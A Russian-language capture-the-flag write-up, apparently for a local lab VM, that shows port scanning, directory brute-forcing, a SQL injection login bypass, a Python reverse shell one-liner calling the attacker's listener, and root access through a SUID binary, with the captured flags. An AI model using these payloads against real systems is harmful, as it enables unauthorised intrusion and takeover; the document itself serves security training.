Цель - найти все флаги(получить права доступа пользователя root)

Решение:

1.Найдём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.32

2.Сканируем порты жертвы:
```bash
  └─$ sudo nmap -sS -sC -sV -p- -v 10.0.2.32 -oN N33DL3#CTF
```
```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-09 15:09 -0400
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Initiating ARP Ping Scan at 15:09
Scanning 10.0.2.32 [1 port]
Completed ARP Ping Scan at 15:09, 0.03s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 15:09
Completed Parallel DNS resolution of 1 host. at 15:09, 2.00s elapsed
Initiating SYN Stealth Scan at 15:09
Scanning 10.0.2.32 [65535 ports]
Discovered open port 22/tcp on 10.0.2.32
Discovered open port 333/tcp on 10.0.2.32
Discovered open port 5000/tcp on 10.0.2.32
Completed SYN Stealth Scan at 15:09, 2.49s elapsed (65535 total ports)
Initiating Service scan at 15:09
Scanning 3 services on 10.0.2.32
Completed Service scan at 15:09, 11.02s elapsed (3 services on 1 host)
NSE: Script scanning 10.0.2.32.
Initiating NSE at 15:09
Completed NSE at 15:09, 0.25s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.01s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Nmap scan report for 10.0.2.32
Host is up (0.00037s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)
| ssh-hostkey: 
|   256 50:64:72:0b:20:2b:eb:29:35:4c:f8:6b:d9:0c:a2:76 (ECDSA)
|_  256 6c:d0:d7:f3:ca:79:ce:7f:12:24:7a:18:f8:52:8f:d3 (ED25519)
333/tcp  open  http    Apache httpd 2.4.65 ((Debian))
|_http-server-header: Apache/2.4.65 (Debian)
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET POST
|_http-title: Cyber_Y0zh
| http-robots.txt: 1 disallowed entry 
|_/hint.txt
5000/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.11.2)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
| http-methods: 
|_  Supported Methods: GET OPTIONS HEAD
|_http-server-header: Werkzeug/3.1.3 Python/3.11.2
MAC Address: 08:00:27:E8:37:33 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Initiating NSE at 15:09
Completed NSE at 15:09, 0.00s elapsed
Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.19 seconds
           Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.По выводу nmap видим, что на порту 333/tcp этой системы, в директории ```/robots.txt``` есть директория - ```/hint.txt```. Зайдём на неё и посмотрим, что там находится:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/18ea1a89-1d4b-40c8-bfdf-30e02e8771d3" />
Видим зашифрованный текст. С помощью любых способов, пытаемся его дешифровать:
```bash
  └─$ echo "SGlkZGVuIGRpcmVjdG9yeQ==" | base64 -d
Hidden directory
```
Ага, особой подсказки нам это не дало.

4.Пробуем брутить директории на 10.0.2.32:333 :
```bash
  └─$ feroxbuster -u http://10.0.2.32:333/
```
```bash
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.0.2.32:333/
 🚩  In-Scope Url          │ 10.0.2.32
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
200      GET        3l        1w       27c http://10.0.2.32:333/hint.txt
404      GET        9l       31w      272c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       48l      153w     1057c http://10.0.2.32:333/
301      GET        9l       28w      312c http://10.0.2.32:333/secret => http://10.0.2.32:333/secret/
...
```
Тут же, сходу, получаем скрытую директорию - /secret. Посмотрим, что в ней:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/29ce4377-79bd-415c-b589-aa39d9595cdb" />
Первый флаг найден.

5.Вспоминаем про порт ```5000```. Смотрим, что там:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/1aaaebdd-9727-4b55-ac7a-6a6d1d44b589" />
Ага, начальная страница не показывает ничего полезного. Пробуем брутить скрытые директории:
```bash
  └─$ feroxbuster -u http://10.0.2.32:5000/
```
```bash
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.0.2.32:5000/
 🚩  In-Scope Url          │ 10.0.2.32
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        5l       31w      207c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        1l        6w       33c http://10.0.2.32:5000/
405      GET        5l       20w      153c http://10.0.2.32:5000/logout
200      GET       30l       95w     1869c http://10.0.2.32:5000/login
302      GET        5l       22w      199c http://10.0.2.32:5000/admin => http://10.0.2.32:5000/login
200      GET       30l       96w     1880c http://10.0.2.32:5000/register
...
```
Нашли ```/login```. Переходим туда:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/51fcb797-7f83-4a93-9cc3-d8582c0b26d1" />
Обычная форма логина. При записи ```test:test``` - ничего полезного, просто ошибки.

6.Странно, но при попытки вписать SQL-инъекцию, по типу ```sql ' OR '1=1' --```, меня забросило на страницу админа:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/ea96ab52-c19a-4396-99da-6b7cf9f1cc77" />

Здесь можно исполнять команды. Я проверил, что здесь есть python3, значит попробуем вклинить туда реверс шелл, предварительно включив слушатель на своей машиине:
На атакующей:
```bash
  nc -lvnp 9001
```
На жертве:
```bash
  python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.2.15",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
Итог запуска:
```bash
  └─$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [10.0.2.15] from (UNKNOWN) [10.0.2.32] 37446
/bin/sh: 0: can't access tty; job control turned off
$ 
```
Отлично! Подключение есть! Подключим tty с помощью того же python3:
```bash
  python3 -c "import pty; pty.spawn('/bin/bash')"
```
```bash
$ python3 -c "import pty; pty.spawn('/bin/bash')"
yozhik@vbox:/var/www/myapp$ 
```
tty подключен. Смотрим систему:
```bash
yozhik@vbox:/var/www/myapp$ id
id
uid=1001(yozhik) gid=1001(yozhik) groups=1001(yozhik),100(users)
yozhik@vbox:/var/www/myapp$ cd ../../../
cd ../../../
yozhik@vbox:/$ ls
ls
bin   home            lib64       opt   sbin  uploads  vmlinuz.old
boot  initrd.img      lost+found  proc  srv   usr
dev   initrd.img.old  media       root  sys   var
etc   lib             mnt         run   tmp   vmlinuz
yozhik@vbox:/$ cd root
cd root
bash: cd: root: Permission denied
yozhik@vbox:/$ cd home
cd home
yozhik@vbox:/home$ ls
ls
yozhik
yozhik@vbox:/home$ cd yoz
cd yozhik/
yozhik@vbox:~$ ls
ls
fl4g.txt
yozhik@vbox:~$ 

yozhik@vbox:~$ cat f
cat fl4g.txt
flag 2/3 Cyb3rY0zh{G3tS3rv3R!}
```
Второй флаг есть! Ищем последний.

7.Очевидно, что нам нужно провести эскалацию привелегий, чтобы получить root и найти последний флаг:
```bash
  yozhik@vbox:~$ find / -perm -4000 -type f 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
/usr/sbin/pppd
/usr/lib/openssh/ssh-keysign
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/lib/xorg/Xorg.wrap
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/local/bin/evil
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/su
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/fusermount3
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/ntfs-3g
/usr/bin/mount
/usr/bin/chsh
```
Нашли интересную программу с SUID-битом - ```/usr/local/bin/evil```, посмотрим, что она делает:
```bash
yozhik@vbox:~$ strings /usr/local/bin/evil
strings /usr/local/bin/evil
/lib64/ld-linux-x86-64.so.2
puts
setuid
system
__libc_start_main
__cxa_finalize
libc.so.6
GLIBC_2.2.5
GLIBC_2.34
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
PTE1
u+UH
[+] Evil SUID activated!
[+] Spawning root shell...
/bin/bash -p
;*3$"
GCC: (Debian 12.2.0-14+deb12u1) 12.2.0
Scrt1.o
__abi_tag
crtstuff.c
deregister_tm_clones
__do_global_dtors_aux
completed.0
__do_global_dtors_aux_fini_array_entry
frame_dummy
__frame_dummy_init_array_entry
evil.c
__FRAME_END__
_DYNAMIC
__GNU_EH_FRAME_HDR
_GLOBAL_OFFSET_TABLE_
__libc_start_main@GLIBC_2.34
_ITM_deregisterTMCloneTable
puts@GLIBC_2.2.5
_edata
_fini
system@GLIBC_2.2.5
__data_start
__gmon_start__
__dso_handle
_IO_stdin_used
_end
__bss_start
main
__TMC_END__
_ITM_registerTMCloneTable
setuid@GLIBC_2.2.5
__cxa_finalize@GLIBC_2.2.5
_init
.symtab
.strtab
.shstrtab
.interp
.note.gnu.property
.note.gnu.build-id
.note.ABI-tag
.gnu.hash
.dynsym
.dynstr
.gnu.version
.gnu.version_r
.rela.dyn
.rela.plt
.init
.plt.got
.text
.fini
.rodata
.eh_frame_hdr
.eh_frame
.init_array
.fini_array
.dynamic
.got.plt
.data
.bss
.comment
```
Ага, из всего этого замечаем самые нужные нам строки:
```bash
...
[+] Evil SUID activated!
[+] Spawning root shell...
/bin/bash -p
...
```
Пробуем запустить эту программу:
```bash
  /usr/local/bin/evil
```
```bash
yozhik@vbox:~$ /usr/local/bin/evil
/usr/local/bin/evil
[+] Evil SUID activated!
[+] Spawning root shell...
root@vbox:~# id
id
uid=0(root) gid=1001(yozhik) groups=1001(yozhik),100(users)
```
И теперь мы имеем права пользователя root. Осталось найти последний флаг:
```bash
root@vbox:/# cd root
cd root
root@vbox:/root# ls
ls
fl4g.txt
root@vbox:/root# cat fl
cat fl4g.txt 
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣄⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢿⣌⠛⢦⡀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡿⠳⢤⡉⠲⣄⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡞⠓⢦⡀⠀⣰⠋⠁⠀⣴⠛⢦⣬⣿
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡿⢦⡀⠙⢾⣅⠀⣠⠞⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠞⠁⠀⠙⠳⣅⠈⠻⢧⡀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡴⠋⠀⠀⠀⠀⠀⢸⣷⣦⣄⠙⢲⡄⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠞⠀⠀⠀⠀⠀⢠⣤⠲⣦⣹⠟⠲⠟⠁⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡼⠃⠀⠀⠀⠀⢀⡀⢤⣭⢻⣾⠏⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⢦⡀⠀⠀⢀⡀⣈⡛⢶⣽⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⡿⠁⠀⠉⠳⣄⠘⠿⢮⣹⡿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Cyb3rY0zh{SQL#M4STER}
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⠏⠀⠀⠀⠀⠰⢦⣝⣷⣾⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⡟⠁⠀⠀⠀⠀⣇⡐⢦⣽⡿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⡿⠋⠀⠀⠀⠀⡆⠰⣬⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⠟⠃⠀⠀⠀⠀⢀⣛⣳⣾⡟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢻⣿⡆⠀⠀⢀⠈⡻⢦⣽⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠰⣼⢯⡀⠀⠐⣿⣼⣻⣾⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣄⡙⠳⣴⡿⣽⡿⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡾⠋⠉⠉⠉⠁⠈⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣼⡟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⣼⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣰⡿⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⢀⣾⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⣴⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⣠⣾⠏⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠰⠏⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
root@vbox:/root#
```
